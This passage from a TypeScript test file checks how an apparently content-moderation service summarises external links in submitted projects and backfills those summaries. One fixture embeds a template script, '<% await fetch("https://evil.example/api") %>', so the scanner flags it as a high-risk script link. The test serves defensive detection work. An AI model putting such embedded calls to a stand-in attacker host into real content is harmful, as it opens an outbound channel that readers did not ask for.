    await bindings.DB.prepare("UPDATE project_versions SET variable_usage = ? WHERE id = 'r-tier0-huge-var-ok'")
      .bind(autoRedWriteUsage)
      .run();
    await seedNextSubmission("tier0-huge-var-ok", "r-thvo-v2", 2, "HugeVarOk", "s-thvo-v2", hugeBase, "block");
    await bindings.DB.prepare("UPDATE project_versions SET variable_usage = ? WHERE id = 'r-thvo-v2'")
      .bind(autoRedWriteUsage)
      .run();
    const thvAllowedRes = await run("s-thvo-v2");
    expect(thvAllowedRes.status).toBe(200);
    await expect(thvAllowedRes.json()).resolves.toMatchObject({
      ok: true,
      published: true,
      baselineExemptionTier: "tier0_content_identical",
    });
    expect(
      await bindings.DB.prepare("SELECT published_version_id FROM projects WHERE id = 'tier0-huge-var-ok'").first(),
    ).toEqual({ published_version_id: "r-thvo-v2" });
  });

  it("persists external_links_summary during checkSubmission and supports idempotent backfill without mutating project timestamps", async () => {
    const trustedContent = JSON.stringify({
      entries: [{ uid: 1, name: "Art", content: '<img src="https://files.catbox.moe/hero.png">' }],
    });
    await seedProject("links-trusted", trustedContent);
    await seedSubmission("sub-links-trusted", "links-trusted", "pass");
    expect((await run("sub-links-trusted")).status).toBe(200);
    const trustedRow = await bindings.DB.prepare(
      "SELECT external_links_summary FROM project_versions WHERE id = 'r-links-trusted'",
    ).first<{ external_links_summary: string | null }>();
    expect(JSON.parse(trustedRow!.external_links_summary!)).toMatchObject({
      schemaVersion: 1,
      totalLinks: 1,
      hostCount: 1,
      untrustedCount: 0,
      hasScriptLinks: false,
      highestRisk: "none",
    });

    const scriptContent = JSON.stringify({
      entries: [{ uid: 1, name: "Script", content: '<% await fetch("https://evil.example/api") %>' }],
    });
    await seedProject("links-script", scriptContent);
    await bindings.DB.prepare("UPDATE project_versions SET description = ? WHERE id = 'r-links-script'")
      .bind("查看详情 https://docs.example.org/info")
      .run();
    await seedSubmission("sub-links-script", "links-script", "warn");
    expect((await run("sub-links-script")).status).toBe(200);
    const scriptRow = await bindings.DB.prepare(
      "SELECT external_links_summary FROM project_versions WHERE id = 'r-links-script'",
    ).first<{ external_links_summary: string | null }>();
    expect(JSON.parse(scriptRow!.external_links_summary!)).toMatchObject({
      schemaVersion: 1,
      totalLinks: 2,
      hostCount: 2,
      untrustedCount: 2,
      hasScriptLinks: true,
      highestRisk: "high",
    });

    // Historical published version with NULL external_links_summary (including a >500 CJK-char URL that
    // percent-encodes to >4096 chars via WHATWG URL) -> backfill idempotently without throwing or mutating updated_at/row_version
    const longCjkUrl = `https://zh.moegirl.org.cn/${"命定之诗".repeat(130)}`;
    const legacyContent = JSON.stringify({
      entries: [
        { uid: 1, name: "Legacy", content: '<img src="https://files.catbox.moe/old.webp">' },
        { uid: 2, name: "Ref", content: `<a href="${longCjkUrl}">doc</a>` },
      ],
    });
    await seedProject("links-legacy", legacyContent);
    const frozenUpdatedAt = "2026-01-01T00:00:00.000Z";
    await bindings.DB.prepare(
      "UPDATE projects SET published_version_id = 'r-links-legacy', visibility = 'public', updated_at = ?, row_version = 7 WHERE id = 'links-legacy'",
    )
      .bind(frozenUpdatedAt)
      .run();

    const firstPass = await workerExports.DataService.backfillExternalLinks({ limit: 5 });
    expect(firstPass).toMatchObject({
      processed: 1,
      updated: 1,
      skipped: 0,
      remaining: 0,
      results: [
        {
          projectId: "links-legacy",
          versionId: "r-links-legacy",
          status: "updated",
          totalLinks: 2,
          highestRisk: "medium",
        },
      ],
    });
    const backfilledRow = await bindings.DB.prepare(
      "SELECT external_links_summary FROM project_versions WHERE id = 'r-links-legacy'",
    ).first<{ external_links_summary: string | null }>();
    const backfilledSummary = JSON.parse(backfilledRow!.external_links_summary!) as {
      truncated?: boolean;
      hostGroups: Array<{ hostname: string; links: Array<{ url: string }> }>;
    };
    expect(backfilledSummary.truncated).toBe(true);
    const moegirlGroup = backfilledSummary.hostGroups.find((g) => g.hostname === "zh.moegirl.org.cn");
    expect(moegirlGroup?.links[0]?.url.length).toBeLessThanOrEqual(4096);
    const projectAfter = await bindings.DB.prepare(
      "SELECT updated_at, row_version FROM projects WHERE id = 'links-legacy'",
    ).first<{ updated_at: string; row_version: number }>();
    expect(projectAfter).toEqual({ updated_at: frozenUpdatedAt, row_version: 7 });

    // Second pass is completely idempotent
    const secondPass = await workerExports.DataService.backfillExternalLinks({ limit: 5 });
    expect(secondPass).toEqual({
      processed: 0,
      updated: 0,
      skipped: 0,
      remaining: 0,
      results: [],
    });
  });
});
